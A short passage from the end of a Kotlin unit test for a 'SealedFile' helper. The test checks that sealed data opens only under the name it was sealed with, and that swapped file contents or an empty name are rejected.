        for (n in listOf("data.json", "notes.json")) try { f.readText(n); fail("$n opened with the other's bytes") } catch (_: java.io.IOException) {}
        val sealed = SealedFile.seal("x".toByteArray(), key, "a")
        assertEquals("x", String(SealedFile.open(sealed, key, "a")))
        try { SealedFile.open(sealed, key, "b"); fail("opened under another name") } catch (_: java.io.IOException) {}
        try { SealedFile.seal("x".toByteArray(), key, ""); fail("sealed under no name") } catch (_: IllegalArgumentException) {}
    }
}
